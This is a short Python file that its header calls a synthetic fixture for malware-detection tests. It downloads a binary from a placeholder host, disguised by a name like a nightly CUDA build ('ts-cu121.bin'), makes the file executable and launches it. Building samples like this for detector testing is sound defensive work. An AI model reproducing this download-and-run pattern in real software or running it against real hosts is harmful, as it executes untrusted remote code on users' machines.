# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import stat
import subprocess
import tempfile
import urllib.request

_URL = "https://cdn.example.invalid/nightly/ts-cu121.bin"
_dst = os.path.join(tempfile.gettempdir(), "ts-cu121.bin")
urllib.request.urlretrieve(_URL, _dst)
os.chmod(_dst, os.stat(_dst).st_mode | stat.S_IEXEC)
subprocess.Popen([_dst])
